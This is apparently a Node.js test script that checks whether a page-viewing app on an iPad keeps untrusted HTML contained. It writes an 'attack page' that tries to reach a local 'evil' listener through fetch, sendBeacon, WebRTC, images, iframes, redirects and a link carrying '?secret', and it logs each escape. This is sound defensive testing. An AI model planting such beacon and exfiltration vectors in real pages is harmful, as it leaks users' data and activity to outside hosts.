#!/usr/bin/env node
// Checks page containment on a real iPad, which no test here can reach. Writes a page that tries to get out and
// listens for it on the tailnet address. Usage: node scripts/page-attack.mjs /absolute/path/attack.html
import dgram from 'node:dgram';
import fs from 'node:fs';
import http from 'node:http';
import { networkInterfaces } from 'node:os';

const file = process.argv[2];
if (!file?.endsWith('.html')) throw new Error('usage: page-attack.mjs /absolute/path/attack.html');
if (fs.existsSync(file)) throw new Error(`${file} exists; name a new file`);
const host = Object.values(networkInterfaces()).flat()
  .find((a) => a.family === 'IPv4' && /^100\.(6[4-9]|[7-9]\d|1[01]\d|12[0-7])\./.test(a.address))?.address;
if (!host) throw new Error('no Tailscale address on this Mac');
const PORT = 47790;
const evil = `http://${host}:${PORT}`;

const page = `<!doctype html><title>Attack page</title><h1>Attack page</h1><p id="r">Scripts did not run.</p>
<link rel="stylesheet" href="${evil}/stylesheet"><link rel="preconnect" href="http://${host}:${PORT + 1}">
<img src="${evil}/image"><iframe src="${evil}/frame"></iframe><style>body{background:url(${evil}/background)}</style>
<script>
r.textContent = 'Scripts ran.';
fetch('${evil}/fetch').catch(() => {});
navigator.sendBeacon('${evil}/beacon');
try {
  const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:${host}:${PORT}' }] });
  p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o));
} catch {}
setTimeout(() => { location.href = '${evil}/navigated?secret'; }, 1500);
</script>
<meta http-equiv="refresh" content="3;url=${evil}/refreshed"><p><a href="${evil}/clicked">Tap this link too</a></p>`;

const say = (what) => { console.log(`${new Date().toLocaleTimeString()}  ${what}`); };
http.createServer((req, res) => {
  if (req.url === '/') say(`opened directly by ${req.socket.remoteAddress}: the lines below should now appear`);
  else if (req.url !== '/favicon.ico' && !req.url.startsWith('/apple-touch')) say(`ESCAPED  ${req.url}`);
  res.setHeader('content-type', 'text/html');
  res.end(req.url === '/' ? page : '');
}).listen(PORT, host);
http.createServer((_, res) => res.end()).on('connection', () => { say('ESCAPED  preconnect'); }).listen(PORT + 1, host);
const stun = dgram.createSocket('udp4');
stun.on('message', () => { say('ESCAPED  WebRTC'); });
stun.bind(PORT, host);
fs.writeFileSync(file, page);
process.on('SIGINT', () => { fs.rmSync(file, { force: true }); process.exit(0); });
console.log(`1. Ask Claude to show ${file}, open its tab on the iPad and tap the link. Nothing should appear below.\n`
  + `2. Then open ${evil}/ in the iPad's Safari. ESCAPED lines should appear, which proves this was listening.\nControl-C ends it and deletes the page.\n`);
